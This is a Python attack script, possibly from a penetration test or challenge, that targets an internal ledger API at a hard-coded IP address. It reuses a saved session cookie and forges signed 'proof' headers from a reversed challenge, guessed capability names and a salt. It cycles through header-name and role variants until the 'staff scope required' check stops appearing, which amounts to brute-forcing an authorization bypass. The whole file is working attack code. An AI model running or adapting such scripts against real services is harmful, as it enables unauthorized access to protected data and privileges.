import hashlib, urllib.request, urllib.error, json
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
lsid=open('fuzz/lsid.txt').read().strip()
def proof(chal, caps, salt="lumora-ledger-v1"):
    return hashlib.sha256((chal[::-1]+"|"+",".join(sorted(caps))+"|"+salt).encode()).hexdigest()
def get(hdrs):
    h={"User-Agent":UA,"Cookie":"lsid="+lsid}; h.update(hdrs)
    r=urllib.request.Request(B+"/api/internal/ledger", headers=h)
    try:
        with urllib.request.urlopen(r, timeout=40) as resp: return resp.status, resp.read().decode()
    except urllib.error.HTTPError as e: return e.code, e.read().decode()
    except Exception as e: return -1, str(e)
cases=[]
chal="AAAA"
for caps in ([], ["customer"], ["staff"], ["seller"], ["user"], ["buyer"], ["ledger"], ["staff","ledger"]):
    p=proof(chal,caps)
    cases.append((f"chalhdr AAAA caps={caps}", {"x-ledger-challenge":chal, "x-ledger-proof":p}))
    cases.append((f"chalhdr+x-caps caps={caps}", {"x-ledger-challenge":chal, "x-ledger-caps":",".join(sorted(caps)), "x-ledger-proof":p}))
# header name variants with caps [] and ["customer"]
for hn in ("x-challenge","x-lchal","x-ledger-chal","challenge"):
    cases.append((f"hdr {hn} caps=[]", {hn:chal, "x-ledger-proof":proof(chal,[])}))
for name,caps in [("x-caps",[]),("x-ledger-caps",[]),("caps",[])]:
    cases.append((f"capshdr {name}", {"x-ledger-challenge":chal, name:"," .join(sorted(caps)), "x-ledger-proof":proof(chal,caps)}))
print("cases", len(cases))
for name,hdrs in cases:
    st,body=get(hdrs)
    ok = "staff scope required" not in body
    print(name, "->", st, body[:100].replace('\n',' '), "OK!!" if ok else "", flush=True)
    if ok: break
print("done")
